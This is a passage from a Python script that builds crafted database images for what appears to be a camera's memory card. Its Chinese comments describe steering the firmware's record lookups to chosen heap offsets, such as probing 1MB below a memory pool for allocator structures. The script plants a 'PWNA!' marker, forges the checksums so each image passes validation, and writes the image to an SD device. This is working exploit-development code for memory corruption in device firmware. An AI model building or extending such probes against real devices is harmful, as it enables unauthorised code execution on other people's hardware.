    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    pts = [0x10000 + (i*R & 0xFFFFFFFF) for i in (222,223,224,225)]
    return bytes(img), dict(R=hex(R), hint=222, 预置="无", 相机落点=[hex(p) for p in pts],
                             目的="1clip环境探1GB段: hint=222落1GB; 媒体区缩小回161MB后库区应在几百MB-4GB内")
def Q2():
    # hint 跳段: HINT=59 → FindNextIndex 从 idx59 扫 → 相机建 59-62 → 落 531-558MB, 零预置
    R = 0x900001
    Rinv = pow(R, -1, 1 << 32)
    def find_idx(avoid):
        for target in range(0x20000, 0x9F0000, 0x10):
            idx = ((target - 0x10000) * Rinv) & 0xFFFFFFFF
            if 1 < idx < 131072 and idx not in avoid:
                if 0x10000 + (idx * R & 0xFFFFFFFF) == target:
                    return idx, target
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set(range(333, 337)))
    IDX_STR, so = find_idx({0, 1, IDX_PATH} | set(range(333, 337)))
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR, 62) + 1, [0, IDX_PATH, IDX_STR], hint=333))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    pts = [0x10000 + (i*R & 0xFFFFFFFF) for i in (333,334,335,336)]
    return bytes(img), dict(R=hex(R), hint=333, 预置="无", 相机落点=[hex(p) for p in pts],
                             目的="1clip环境探1GB段: hint=333落1GB; 媒体区缩小回161MB后库区应在几百MB-4GB内")

def R1():
    # 负方向探测: R=0x7ff780 (偶数合法, 真库R=0xa0也偶), hint=511 → 相机建 idx512-515
    # idx512 → 0x10000+512×0x7ff780 = 0xFFF00000 = pool-1MB; 513-515 → +7.5/+15/+22.5MB 池内安全
    R = 0x7ff780
    def find_idx(avoid):
        # 偶数R无逆 → 直接枚举 idx 找池内落点
        for idx in range(2, 131072):
            if idx in avoid: continue
            off = 0x10000 + (idx * R & 0xFFFFFFFF)
            if 0x20000 <= off <= 0x9F0000 - 0x200:
                return idx, off
        raise RuntimeError("no idx")
    IDX_PATH, po = find_idx(set(range(511, 516)))
    IDX_STR, so = find_idx({0, 1, IDX_PATH} | set(range(511, 516)))
    img = bytearray(base_img(R, max(IDX_PATH, IDX_STR, 515) + 1, [0, IDX_PATH, IDX_STR], hint=511))
    def put_string(img, index, value):
        off = 0x10000 + (index * R & 0xFFFFFFFF)
        img[off] = 1
        struct.pack_into('<I', img, off+4, 0xFFFFFFFF)
        struct.pack_into('<H', img, off+8, (len(value)<<1)|1)
        img[off+10:off+10+len(value)] = value
        img[off+10+len(value)] = 0
        struct.pack_into('<H', img, off+0x90, gen_db.calc_checksum(img, off, 0x90) % gen_db.MOD_REC)
    put_string(img, IDX_PATH, b"/PRIVATE/M4ROOT/CLIP/C0062.MP4")
    put_string(img, IDX_STR, b"PROBE06-AAAAAAAAAAAAA0000A/PWNA!")
    root = gen_db.REC_BASE
    struct.pack_into('<H', img, root+0x50, IDX_PATH & 0xFFFF)
    struct.pack_into('<H', img, root+0x52, IDX_STR & 0xFFFF)
    img[root+0x5C] = ((1 if IDX_PATH > 0xFFFF else 0) | (2 if IDX_STR > 0xFFFF else 0))
    struct.pack_into('<H', img, root+0x90, gen_db.calc_checksum(img, root, 0x90) % gen_db.MOD_REC)
    for i in range(15):
        off = gen_db.BITMAP + i*0x400
        struct.pack_into('<I', img, gen_db.CHUNK_CK+4*i, gen_db.calc_checksum(img, off, 0x400) % gen_db.MOD_HDR)
    for ck, s, l in ((gen_db.CK0,0,0x3FFC),(gen_db.CK1,0x7C40,0x3BC),(gen_db.CK2,0x8000,0x3FFC),(gen_db.CK3,0xC000,0x3FFC)):
        struct.pack_into('<I', img, ck, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    pts = [0x10000 + (i*R & 0xFFFFFFFF) for i in (512,513,514,515)]
    return bytes(img), dict(R=hex(R), hint=511, 相机落点=[hex(p) for p in pts],
                             idx512_负方向="pool-1MB",
                             目的="负方向第一探: pool正下方1MB是什么(arena头/分配器/洞); 新R需重验Load")

def main():
    which = sys.argv[1].upper()
    build_only = "--build-only" in sys.argv
    img, params = globals()[which]()
    out = f"{W}/DATABASE.CARD{which}.BIN"
    open(out, 'wb').write(img)
    sha = hashlib.sha256(img).hexdigest()
    # 落台账: 时间 + 全参数 + sha
    pstr = " ".join(f"{k}={v}" for k, v in params.items())
    if build_only:
        log_append(f"构建卡{which} (--build-only): {pstr} sha256={sha}")
    else:
        subprocess.run(["cp", out, CARD], check=True)
        subprocess.run(["sync"], check=True)
        r = subprocess.run(["sha256sum", CARD], capture_output=True, text=True).stdout.split()[0]
        if r != sha:
            log_append(f"构建卡{which} **写入失败**: {pstr} sha256={sha} 卡上={r[:16]}")
            print(f"✗ 写入失败! 卡上 {r[:16]}"); sys.exit(1)
        subprocess.run(["udisksctl", "unmount", "-b", "/dev/sdg1"], check=True)
        log_append(f"构建并写卡{which} (验证一致, 已弹出): {pstr} sha256={sha}")
        print(f"✓ 卡{which} 写入验证一致, 已弹出")
        print(f"  {pstr}")
    print(f"sha256={sha}")

if __name__ == "__main__":
    main()
